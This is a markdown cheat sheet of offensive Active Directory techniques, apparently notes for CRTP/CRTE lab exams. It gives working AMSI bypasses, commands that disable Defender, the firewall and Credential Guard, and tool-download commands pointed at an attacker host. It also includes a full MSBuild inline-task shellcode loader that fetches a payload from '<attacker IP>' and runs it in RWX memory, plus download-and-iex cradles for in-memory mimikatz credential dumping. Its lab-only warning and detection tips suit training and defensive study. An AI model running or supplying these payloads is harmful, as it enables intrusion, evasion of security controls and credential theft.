# 🧰 Active Directory – Operational Tips & Toolkit

> 📝 Notes on the practical things you use all the time in CRTP / CRTE: loading tools with OPSEC in mind, moving them between machines, pivoting through the firewall, conversions (hash / ccache / base64), dealing with protections (AMSI / Defender / WDAC / Credential Guard / EDR), and quick credential collection.
>
> ⚠️ **Warning:** the commands that disable protections (Defender / Credential Guard / Firewall) and the AMSI bypass **are written to the event log and weaken the machine**. Use them only in the lab or an authorized test, and understand that they are **loud** (🔴). Replace placeholders such as `<AES256 key>`, `<password>` and `<attacker IP>` with your own values.

## 🔑 OPSEC key

| Symbol | Meaning |
|---|---|
| 🟢 | Quiet: hard to detect |
| 🟡 | Medium: may get logged |
| 🔴 | Loud: easily detected (MDI / SIEM / EDR) |

---

# 1️⃣ Loading tools

[![GitHub](https://img.shields.io/badge/GitHub-OmerYa%2FInvisi--Shell-181717?logo=github)](https://github.com/OmerYa/Invisi-Shell)
[![GitHub](https://img.shields.io/badge/GitHub-PowerShellMafia%2FPowerSploit-181717?logo=github)](https://github.com/PowerShellMafia/PowerSploit)

```powershell
# InviShell (Invisi-Shell) – disables ScriptBlock/Module logging and AMSI for this session only
C:\AD\Tools\InviShell\RunWithRegistryNonAdmin.bat        # without admin
C:\AD\Tools\InviShell\RunWithPathAsAdmin.bat             # with admin

# AD Module (no installation needed – just a DLL)
Import-Module C:\AD\Tools\ADModule\ActiveDirectory\ActiveDirectory.psd1

# PowerView
. C:\AD\Tools\PowerView.ps1
```

📌 **Explanation:** Open **InviShell first**, then load PowerView inside it → logging is disabled for the session. Use a **separate session** for the AD Module, apart from PowerView, to stay quieter.

```powershell
# copy InviShell to another machine (the DLL + the bat)
echo F | xcopy C:\AD\Tools\InviShell\InShellProf.dll \\SYS-DC.techsys.corp\C$\Users\Public\Downloads\InShellProf.dll /Y
echo F | xcopy C:\AD\Tools\InviShell\RunWithPathAsAdmin.bat \\SYS-DC.techsys.corp\C$\Users\Public\Downloads\RunWithPathAsAdmin.bat /Y
```

🕵️ **OPSEC:** 🟢 InviShell is the quietest way to run PowerShell tooling. Copying files over `C$` = 🟡 (Event 5145).

---

# 2️⃣ Tool Transfer

```powershell
# from your current machine to another (SMB)
echo F | xcopy C:\AD\Tools\Loader.exe \\SYS-DC\C$\Users\Public\Loader.exe /Y

# with local credentials to another machine (mount → copy → unmount)
net use x: \\us-mailmgmt\C$\Users\Public /user:us-mailmgmt\Administrator <password>
echo F | xcopy C:\AD\Tools\Loader.exe x:\Loader.exe
net use x: /d

# from your own web server (HTTP)
bitsadmin /transfer job /priority normal http://<attacker IP>:8080/Loader.exe C:\Users\Public\Loader.exe
certutil -urlcache -f http://<attacker IP>:8080/Loader.exe C:\Users\Public\Loader.exe
```

📌 **Explanation:** `bitsadmin` uses the BITS service (slightly quieter), while `certutil -urlcache` is well known and easily detected. `net use` with local creds helps when there is no trust or you want to use a local admin account on a specific machine.

🕵️ **OPSEC:** 🔴 `certutil` is among the most watched. 🟡 `bitsadmin`. Prefer an internal SMB copy.

---

# 3️⃣ Pivoting through the firewall (portproxy)

```powershell
# open a local port that leads to a service inside the network (listen 8080 → forward to target:80)
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=<internal target IP>

# list all port proxies
netsh interface portproxy show all

# delete it when you are done
netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=0.0.0.0
```

📌 **Explanation:** It turns the machine you are on into a **relay**: anyone who talks to its `listenport` is connected to `connectaddress:connectport`. Useful for going through a reachable machine to an internal service you cannot reach, or for letting tooling on a machine talk to your web server through `127.0.0.1`.

🕵️ **OPSEC:** 🟡 It changes network settings on the machine and needs admin. Delete the rule when you are done.

---

# 4️⃣ Session Cosmetics

```powershell
# change the PowerShell window title
$host.ui.RawUI.WindowTitle = "NAME"
$host.ui.RawUI.WindowTitle = "$env:computername $env:username"   # handy for knowing where you are

# change the cmd window title
title NAME
```

📌 **Explanation:** Not an attack technique, but it keeps you from mixing up several open sessions for different machines/users.

---

# 5️⃣ Conversions & Encoding

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)
[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fkekeo-181717?logo=github)](https://github.com/gentilkiwi/kekeo)
[![GitHub](https://img.shields.io/badge/GitHub-skelsec%2Fminikerberos-181717?logo=github)](https://github.com/skelsec/minikerberos)

```powershell
# password → hash (NTLM / AES) with Rubeus
Rubeus.exe hash /password:<password> /user:<DOMAIN\USER> /domain:<FULL.DOMAIN>

# load a user's credentials into a variable (for -Credential)
$SecPassword = ConvertTo-SecureString '<password>' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('essos\missandei', $SecPassword)

# ccache (Linux/impacket) → kirbi (Windows/Rubeus)
kekeo.exe "misc::convert kirbi C:\path\ticket.ccache" "exit"
Minikerberos-ccache2kirbi.exe <user>@<DOMAIN>.ccache .

# encode a file's contents as Base64 (Unicode – ready for -EncodedCommand or a download cradle)
[Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes((Get-Content "C:\AD\Tools\script.ps1" -Raw)))

# convert a file to ASCII (fixes encoding problems in server lists)
Get-Content InputFile | Set-Content -Encoding ascii OutputFile

# unzip from the command line (without tools)
tar -xf file.zip
```

📌 **Explanation:** `Rubeus hash` gives you the NTLM, AES128 and AES256 from the password so you can do OPtH with AES (quieter than RC4). Converting ccache ↔ kirbi helps when switching between Linux tools (impacket / certipy) and Windows tools (Rubeus / Mimikatz).

---

# 6️⃣ Dealing with protections (AMSI / AV / WDAC / Credential Guard / EDR)

> 🔴 **This whole section is loud.** Commands that disable a protection are plainly visible to defenders. They are here for knowledge and the lab environment.

## 6.1 AMSI Bypass

[![GitHub](https://img.shields.io/badge/GitHub-senzee1984%2FAmsi__Bypass__In__2023-181717?logo=github)](https://github.com/senzee1984/Amsi_Bypass_In_2023)

```powershell
# (a) obfuscated – sets amsiInitFailed = true
S`eT-It`em ( 'V'+'aR' + 'IA' + ('blE:1'+'q2') + ('uZ'+'x') ) ( [TYpE]( "{1}{0}"-F'F','rE' ) ) ; ( Get-varI`A`BLE ( ('1Q'+'2U') +'zX' ) -VaL )."A`ss`Embly"."GET`TY`Pe"(( "{6}{3}{1}{4}{2}{0}{5}" -f('Uti'+'l'),'A',('Am'+'si'),('.Man'+'age'+'men'+'t.'),('u'+'to'+'mation.'),'s',('Syst'+'em') ) )."g`etf`iElD"( ( "{0}{2}{1}" -f('a'+'msi'),'d',('I'+'nitF'+'aile') ),( "{2}{4}{0}{1}{3}" -f ('S'+'tat'),'i',('Non'+'Publ'+'i'),'c','c,' ))."sE`T`VaLUE"( ${n`ULl},${t`RuE} )

# (b) Base64 – looks for AmsiUtils / amsiInitFailed in encoded form
[Ref].Assembly.GetType('System'+'.Management.Automation.'+$([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('QQBtAHMAaQBVAHQAaQBsAHMA')))).GetField($([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('YQBtAHMAaQBJAG4AaQB0AEYAYQBpAGwAZQBkAA=='))),'NonPublic,Static').SetValue($null,$true)

# (c) Memory patch – overwrites amsiContext (looks for *iUtils / *Context)
$a=[Ref].Assembly.GetTypes();Foreach($b in $a){if($b.Name -like "*iUtils"){$c=$b}};$d=$c.GetFields('NonPublic,Static');Foreach($e in $d){if($e.Name -like "*Context"){$f=$e}};$g=$f.GetValue($null);[IntPtr]$ptr=$g;[Int32[]]$buf=@(0);[System.Runtime.InteropServices.Marshal]::Copy($buf,0,$ptr,1)

# AMSI bypass inside a remote session (Invoke-Command)
Invoke-Command -Scriptblock {<AMSI bypass from above>} -Session $sess
```

📌 **Explanation:** All of these stop AMSI from scanning what comes next in the **same process**. (a) and (b) set `amsiInitFailed`, and (c) patches memory. Microsoft keeps updating its signatures, so any of them may be detected → try another one or use InviShell instead.

🕵️ **OPSEC:** 🔴 Known signatures; some are caught before they even run. InviShell is quieter.

## 6.2 Disabling Defender / Firewall

```powershell
Set-MpPreference -DisableRealtimeMonitoring $true
Set-MpPreference -DisableIOAVProtection $true
Set-MpPreference -DisableBehaviorMonitoring $true
netsh advfirewall set allprofiles state off
Set-ExecutionPolicy Unrestricted -Force
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f
```

📌 **Explanation:** These turn off real-time protection and the firewall. They need admin, and **Tamper Protection** (if enabled) blocks `Set-MpPreference`. `Set-ExecutionPolicy` is not a real protection (easy to get around), but changing it makes running scripts easier.

🕵️ **OPSEC:** 🔴 Event 5001 (Defender turned off), and firewall changes are logged. MDE detects tampering.

## 6.3 Credential Guard

```powershell
# 1) running?  (SecurityServicesRunning contains 1 = Credential Guard)
(Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard).SecurityServicesRunning
# {1} = running   |   {0} = off

# 2) locked with a UEFI lock?  (LsaCfgFlags = 2 means running without a UEFI lock → it can be turned off)
reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v LsaCfgFlags

# 3) turn it off (needs a reboot)
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" /v LsaCfgFlags /t REG_DWORD /d 0 /f
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\DeviceGuard" /v LsaCfgFlags /t REG_DWORD /d 0 /f
shutdown /r /t 0
```

📌 **Explanation:** Credential Guard isolates the LSASS secrets in VBS, so `sekurlsa::logonpasswords` does not work. If `LsaCfgFlags = 2` (no UEFI lock), you can turn it off through the registry + a reboot, and after the reboot credentials will be in memory again. With a UEFI lock, the registry alone is not enough. **Even with Credential Guard** you can take **service tickets** (`sekurlsa::ekeys` / Kerberos): see the Lateral Movement section.

🕵️ **OPSEC:** 🔴 Rebooting a DC/server is extremely noticeable.

## 6.4 WDAC (Windows Defender Application Control)

```powershell
# 1) enabled?  (UsermodeCodeIntegrityPolicyEnforcementStatus: 2 = enforced, 0 = off)
(Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard).UsermodeCodeIntegrityPolicyEnforcementStatus

# 2) policies are stored here
#    C:\Windows\System32\CodeIntegrity
#    C:\Windows\System32\CodeIntegrity\CiPolicies\Active

# 3) convert the .bin to XML to read the rules and look for "Allow" (CIPolicyParser.ps1)
ConvertFrom-CIPolicy -BinaryFilePath DG.bin.p7 -XmlFilePath policy.xml
```

📌 **Explanation:** WDAC decides which executables/scripts are allowed to run. If you read the policy and find **Allowed** paths or publishers, you can run your tools from those paths or signed by those publishers (LOLBAS, or folders such as `C:\Windows\Tasks`). Enforcement (2) versus audit (anything else).

🕵️ **OPSEC:** 🟡 Reading the policies is quiet enumeration; running what is blocked is what gets noticed.

## 6.5 Checking for EDR

[![GitHub](https://img.shields.io/badge/GitHub-PwnDexter%2FInvoke--EDRChecker-181717?logo=github)](https://github.com/PwnDexter/Invoke-EDRChecker)

```powershell
Invoke-EDRChecker                                   # the current machine
Invoke-EDRChecker -Remote -ComputerName <Computer>  # a remote machine
```

📌 **Explanation:** It looks for processes / services / DLLs / drivers known to belong to EDR/AV products, so you know what you are facing **before** running your tools.

🕵️ **OPSEC:** 🟢 Local recon, but it reads a lot of things.

## 6.6 Masquerading and Shellcode

[![GitHub](https://img.shields.io/badge/GitHub-electron%2Frcedit-181717?logo=github)](https://github.com/electron/rcedit)
[![GitHub](https://img.shields.io/badge/GitHub-TheWover%2Fdonut-181717?logo=github)](https://github.com/TheWover/donut)

```powershell
# change your tool's metadata (ProductName / FileDescription...) so it looks legit
rcedit-x64.exe payload.exe --set-version-string "ProductName" "<product name>"

# convert an EXE/DLL to shellcode (donut) to inject it in memory without dropping a file
donut.exe -f 1 -p "<args>" -i executable.exe -o out.bin
# example: donut.exe -f 1 -p "-sc -f --write nano.dmp" -i nanodump.x64.exe -o nano.bin
```

📌 **Explanation:** `rcedit` edits a file's properties so it looks like an ordinary program. `donut` produces shellcode from an executable for in-memory execution (loaders / injection) without writing the EXE to disk.

🕵️ **OPSEC:** 🔴 Evasion techniques; modern EDR detects injection and unsigned modules.

## 6.7 Getting past AppLocker / Application Whitelisting

[![GitHub](https://img.shields.io/badge/GitHub-api0cradle%2FUltimateAppLockerByPassList-181717?logo=github)](https://github.com/api0cradle/UltimateAppLockerByPassList)
[![GitHub](https://img.shields.io/badge/GitHub-o1mate%2FAppLocker--Bypass-181717?logo=github)](https://github.com/o1mate/AppLocker-Bypass)

📌 **The idea:** AppLocker (and WDAC) block executables/scripts that are not approved. Getting past them = running the code through a **Microsoft-signed binary (LOLBAS)** that is already allowed, so it is not checked as your own EXE/DLL. The best-known method is **MSBuild**: it compiles and runs C# **inline** from a `.csproj` file without dropping an EXE on disk (MITRE **T1127.001**).

### MSBuild inline task (the exam's `Bypass.csproj`)

```xml
<!-- run it with:  C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe Bypass.csproj
     replace PayloadUrl with your own shellcode URL (for example from Metasploit / Cobalt Strike / donut) -->
<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="MSBuild">
    <MSBuildTest/>
  </Target>

  <UsingTask TaskName="MSBuildTest"
             TaskFactory="CodeTaskFactory"
             AssemblyFile="C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Build.Tasks.v4.0.dll">
    <ParameterGroup />
    <Task>
      <Code Type="Class" Language="cs">
        <![CDATA[
        using System;
        using System.Net;
        using System.Runtime.InteropServices;
        using Microsoft.Build.Framework;
        using Microsoft.Build.Utilities;

        public class MSBuildTest : Task, ITask
        {
            private const string PayloadUrl = "http://<attacker IP>:80/download/file.bin";

            public override bool Execute()
            {
                try
                {
                    Log.LogMessage(MessageImportance.High, "[*] Downloading payload from " + PayloadUrl);

                    byte[] shellcode;
                    using (var client = new WebClient())
                    {
                        shellcode = client.DownloadData(PayloadUrl);
                    }

                    Log.LogMessage(MessageImportance.High, "[*] Payload size: " + shellcode.Length + " bytes");

                    IntPtr hKernel = LoadLibrary("kernel32.dll");
                    if (hKernel == IntPtr.Zero) { Log.LogError("[-] LoadLibrary failed"); return false; }

                    IntPtr pVirtualAlloc  = GetProcAddress(hKernel, "VirtualAlloc");
                    IntPtr pCreateThread  = GetProcAddress(hKernel, "CreateThread");
                    IntPtr pWaitForSingle = GetProcAddress(hKernel, "WaitForSingleObject");

                    if (pVirtualAlloc == IntPtr.Zero || pCreateThread == IntPtr.Zero || pWaitForSingle == IntPtr.Zero)
                    {
                        Log.LogError("[-] Failed to resolve API addresses");
                        return false;
                    }

                    var VirtualAlloc = Marshal.GetDelegateForFunctionPointer<AllocateVirtualMemoryDelegate>(pVirtualAlloc);
                    var CreateThread = Marshal.GetDelegateForFunctionPointer<CreateThreadDelegate>(pCreateThread);
                    var WaitForSingleObject = Marshal.GetDelegateForFunctionPointer<WaitForSingleObjectDelegate>(pWaitForSingle);

                    IntPtr hMemory = VirtualAlloc(
                        IntPtr.Zero,
                        (uint)shellcode.Length,
                        0x00001000 | 0x00002000,   // MEM_COMMIT | MEM_RESERVE
                        0x40);                      // PAGE_EXECUTE_READWRITE

                    if (hMemory == IntPtr.Zero) { Log.LogError("[-] VirtualAlloc failed"); return false; }

                    Log.LogMessage(MessageImportance.High, "[*] Memory allocated at 0x" + hMemory.ToString("X"));
                    Marshal.Copy(shellcode, 0, hMemory, shellcode.Length);

                    IntPtr hThread = CreateThread(IntPtr.Zero, 0, hMemory, IntPtr.Zero, 0, IntPtr.Zero);
                    if (hThread == IntPtr.Zero) { Log.LogError("[-] CreateThread failed"); return false; }

                    Log.LogMessage(MessageImportance.High, "[*] Thread started, waiting...");
                    WaitForSingleObject(hThread, 0xFFFFFFFF);   // INFINITE
                    Log.LogMessage(MessageImportance.High, "[+] Thread finished");

                    return true;
                }
                catch (Exception ex)
                {
                    Log.LogError("[-] Exception: " + ex.ToString());
                    return false;
                }
            }

            [DllImport("kernel32", CharSet = CharSet.Ansi, SetLastError = true)]
            private static extern IntPtr LoadLibrary([MarshalAs(UnmanagedType.LPStr)] string lpFileName);

            [DllImport("kernel32", CharSet = CharSet.Ansi, SetLastError = true)]
            private static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

            [UnmanagedFunctionPointer(CallingConvention.StdCall)]
            private delegate IntPtr AllocateVirtualMemoryDelegate(
                IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

            [UnmanagedFunctionPointer(CallingConvention.StdCall)]
            private delegate IntPtr CreateThreadDelegate(
                IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress,
                IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

            [UnmanagedFunctionPointer(CallingConvention.StdCall)]
            private delegate uint WaitForSingleObjectDelegate(IntPtr hHandle, uint dwMilliseconds);
        }
        ]]>
      </Code>
    </Task>
  </UsingTask>
</Project>
```

📌 **Explanation:**
- `MSBuild.exe` is **signed by Microsoft** and allowed in most AppLocker policies (Windows path) → it compiles the `CodeTaskFactory` C# in memory and runs it → your code ran **without an EXE/DLL on disk**.
- The C# itself performs **classic shellcode injection**: `VirtualAlloc` with RWX (`0x40`) → `Marshal.Copy` for the shellcode → `CreateThread`. The shellcode comes from your web server (`<attacker IP>`).
- Alternatives with `AddInProcess32` / `InstallUtil` / `regsvr32` / `mshta` are all in **UltimateAppLockerByPassList**.

🕵️ **OPSEC:** 🔴 `MSBuild.exe` opening a network connection or spawning an unusual child is watched by every EDR; and RWX allocation + CreateThread is one of the best-known injection signatures.

🛡️ **Detection:** watch for `MSBuild.exe` launched from an unusual path/parent or making network connections; turn on AppLocker **Enforce** for DLLs too, not just EXEs; and WDAC is harder to get past than AppLocker.

---

# 7️⃣ Collecting credentials quickly

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FSafetyKatz-181717?logo=github)](https://github.com/GhostPack/SafetyKatz)
[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)

```powershell
# if AV is running and you cannot drop a loader: AMSI bypass → mimikatz in memory → ekeys
$h=New-Object -ComObject Msxml2.XMLHTTP;$h.open('GET','http://<attacker IP>:8008/amsibypass.txt',$false);$h.send();iex $h.responseText
$h=New-Object -ComObject Msxml2.XMLHTTP;$h.open('GET','http://<attacker IP>:8008/Invoke-Mimi.ps1',$false);$h.send();iex $h.responseText
Invoke-Mimi -Command '"sekurlsa::ekeys"'

# SafetyKatz – secrets + elevate
SafetyKatz.exe "privilege::debug" "token::elevate" "lsadump::secrets" "exit"
```

📌 **Explanation:** The first flow fetches the AMSI bypass and mimikatz as **text from a web server** and runs them in memory (`iex`) without writing an EXE → it avoids AV that scans files on disk. Full dumping details (LSASS, comsvcs, ekeys, DCSync, PtH, PtT) are in the **Lateral Movement note**, sections 5 and 6.

🕵️ **OPSEC:** 🔴 Any contact with LSASS is noticed (Event 10 / EDR). `lsadump::secrets` needs SYSTEM.

---

# 8️⃣ Privileges and accounts

```powershell
# add a domain user to the local Administrators group
net localgroup Administrators <DOMAIN\username> /add

# add a user to a domain group
net group "Domain Group" <DomainUser> /add /domain

# any certificates in the user's store?
certutil -store My
```

📌 **Explanation:**
- `net localgroup Administrators` gives local admin on the machine you are on (useful once you have gained privileges).
- 💡 **An important ACL note:** if you move a user into an **OU** where you hold **GenericAll / GenericWrite**, the same permission is inherited on that user → you can then perform Shadow Creds / targeted Kerberoast / a password reset on it.

🕵️ **OPSEC:** 🟡 Group membership changes are logged (4732 / 4728).

---

# 9️⃣ PowerShell Remoting to an IP (TrustedHosts)

```powershell
# to use PSRemoting to an IP (not a name), edit TrustedHosts
Set-Item WSMan:\localhost\Client\TrustedHosts * -Force
Enter-PSSession <IP> -Authentication NegotiateWithImplicitCredential
```

📌 **Explanation:** Kerberos needs a name (SPN), so connecting to an **IP** requires NTLM/Negotiate → the target must be in TrustedHosts. Useful in the PAM trust case, when you enter production by IP.

🕵️ **OPSEC:** 🟡 You are changing a setting on your own machine (not the target).

---

# 🔟 Finding JEA files / tickets / tools

```powershell
# JEA config files (Just Enough Administration) – may contain privileged endpoints
Get-ChildItem -Path C:\ -Recurse -Force -Include *.pssc,*.psrc -ErrorAction SilentlyContinue | Select-Object FullName,Length,LastWriteTime
```

📌 **Explanation:** `.pssc` (session config) and `.psrc` (role capability) files define the JEA endpoints; reading them shows which commands/roles are available and might be used for escalation.

---

# 📚 Bypass tooling and references

> Specialized tools that are updated constantly. The practical details of LSASS dumping under protection (PPL / Credential Guard / MDI) are in the **Lateral Movement** note, section 5.

- **AppLocker / WDAC:** [UltimateAppLockerByPassList](https://github.com/api0cradle/UltimateAppLockerByPassList) · [AppLocker-Bypass](https://github.com/o1mate/AppLocker-Bypass)
- **PPL (Protected Process Light):** [PPLBlade](https://github.com/tastypepperoni/PPLBlade) · [PPLwindow](https://github.com/R41N3RZUF477/PPLwindow) · [WSASS](https://github.com/TwoSevenOneT/WSASS) · [Unit42 – Bypassing PPL](https://unit42.paloaltonetworks.com/bypassing-windows-ppl-pplhost/)
- **Credential Guard:** [BypassCredGuard](https://github.com/wh0amitz/BypassCredGuard) · [NativeBypassCredGuard](https://github.com/ricardojoserf/NativeBypassCredGuard)
- **LSASS dump / injection:** [nanodump](https://github.com/fortra/nanodump) · [donut](https://github.com/TheWover/donut)
- **Browser credentials:** [HackBrowserData](https://github.com/moonD4rk/HackBrowserData)
- **EDR recon:** [Invoke-EDRChecker](https://github.com/PwnDexter/Invoke-EDRChecker)

